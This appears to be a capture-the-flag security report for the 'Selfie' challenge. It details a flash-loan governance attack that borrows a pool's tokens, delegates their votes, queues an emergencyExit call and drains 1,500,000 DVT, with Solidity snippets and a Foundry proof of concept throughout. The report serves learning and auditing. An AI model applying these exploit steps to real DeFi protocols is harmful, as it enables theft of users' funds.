# Security Report: Selfie

## 1. Vulnerability Summary

The `SelfiePool` contains a vulnerability that allows an attacker to temporarily acquire sufficient governance voting power through a flash loan and use it to queue a malicious governance action.

The underlying voting token implements delegation through its `delegate()` functionality. By borrowing the pool's entire token balance and delegating those tokens to an attacker-controlled contract, the attacker temporarily obtains enough voting power to satisfy the governance threshold.

The attacker then queues a governance action targeting the pool's privileged `emergencyExit()` function.

Although the borrowed tokens are returned before the flash loan completes, the governance action remains queued and can be executed after the mandatory two-day delay.

This allows the attacker to drain the entire pool without maintaining the borrowed voting tokens.

## 2. Affected Code

### A. Flash Loan Mechanism

**Contract:** `SelfiePool.sol`  
**Function:** `flashLoan()`

```solidity
token.transfer(address(_receiver), _amount);

if (
    _receiver.onFlashLoan(
        msg.sender,
        _token,
        _amount,
        0,
        _data
    ) != CALLBACK_SUCCESS
) {
    revert CallbackFailed();
}

if (
    !token.transferFrom(
        address(_receiver),
        address(this),
        _amount
    )
) {
    revert RepayFailed();
}
```

**Root Cause:**

The flash loan mechanism temporarily transfers the pool's entire token balance to the receiver and allows it to execute arbitrary callback logic before repayment.

The callback can interact with the governance system while the borrowed tokens are held by the receiver.

### B. Governance Voting Threshold

**Contract:** `SimpleGovernance.sol`

```solidity
function _hasEnoughVotes(address who)
    private
    view
    returns (bool)
{
    uint256 balance = _votingToken.getVotes(who);

    uint256 halfTotalSupply =
        _votingToken.totalSupply() / 2;

    return balance > halfTotalSupply;
}
```

**Root Cause:**

Governance authorization depends on the caller's current delegated voting power.

The contract does not establish that the voting power used to authorize an action originated from tokens held independently of a temporary flash loan.

### C. Delayed Governance Execution

```solidity
function _canBeExecuted(uint256 actionId)
    private
    view
    returns (bool)
{
    GovernanceAction memory actionToExecute =
        _actions[actionId];

    if (actionToExecute.proposedAt == 0)
        return false;

    uint64 timeDelta;

    unchecked {
        timeDelta =
            uint64(block.timestamp) -
            actionToExecute.proposedAt;
    }

    return
        actionToExecute.executedAt == 0 &&
        timeDelta >= ACTION_DELAY_IN_SECONDS;
}
```

The queued action remains valid after the flash loan has been repaid.

The delay postpones execution but does not revalidate the proposer's voting power.

## 3. Exploitation Mechanism

The attack consists of three stages.

### Stage 1 – Obtain Temporary Voting Power

The attacker requests a flash loan of the entire pool balance:

```solidity
pool.flashLoan(
    IERC3156FlashBorrower(address(this)),
    address(token),
    amount,
    abi.encode(recovery)
);
```

The pool transfers 1,500,000 DVT to the attacker contract.

Inside the callback, the attacker delegates voting power:

```solidity
IVotes(address(token)).delegate(address(this));
```

This gives the attacker contract sufficient voting power to pass the governance threshold.

### Stage 2 – Queue a Malicious Governance Action

The attacker prepares calldata targeting the pool's emergency withdrawal function:

```solidity
bytes memory data = abi.encodeWithSignature(
    "emergencyExit(address)",
    recovery
);
```

The action is queued:

```solidity
actionId = governance.queueAction(
    address(pool),
    0,
    data
);
```

The governance contract accepts the proposal because the attacker temporarily possesses sufficient voting power.

The attacker then approves repayment:

```solidity
token.approve(address(pool), _amount + fee);
```

The flash loan completes, returning the borrowed tokens to the pool.

### Stage 3 – Execute the Queued Action

After the mandatory two-day delay:

```solidity
vm.warp(block.timestamp + 2 days);

governance.executeAction(id);
```

The governance contract executes the queued call against `SelfiePool`.

The pool's `emergencyExit()` function transfers its entire token balance to the designated recovery address.

## 4. Proof of Concept (Foundry)

### Step 1 – Initiate Flash Loan

```solidity
pool.flashLoan(
    attacker,
    address(token),
    TOKENS_IN_POOL,
    data
);
```

### Step 2 – Retrieve Governance Action ID

```solidity
uint256 id = attacker.actionId();
```

The action ID is stored inside the attack contract during the flash loan callback.

### Step 3 – Advance Time

```solidity
vm.warp(block.timestamp + 2 days);
```

This satisfies the governance execution delay.

### Step 4 – Execute Governance Action

```solidity
governance.executeAction(id);
```

The queued `emergencyExit()` call executes and transfers the pool's funds to the recovery address.

## 5. Security Impact

- **Governance Manipulation:** Temporary flash-loaned voting power can authorize privileged governance actions.
- **Unauthorized Fund Extraction:** An attacker can queue an action targeting the pool's emergency withdrawal functionality.
- **Complete Pool Drain:** The entire 1,500,000 DVT balance can be transferred to an attacker-controlled recovery address.
- **No Long-Term Capital Requirement:** The attacker returns the borrowed tokens before the governance action is executed.

## 6. Conclusion

The vulnerability originates from allowing flash-loaned voting power to authorize persistent governance actions.

Although the borrowed tokens are returned immediately after the callback, the queued governance action remains valid and executable after the required delay.

This creates a disconnect between temporary voting power and persistent governance authority.

**Result:** The Foundry PoC successfully demonstrates a flash-loan-based governance attack that allows the attacker to queue and execute an emergency withdrawal, draining the entire SelfiePool.
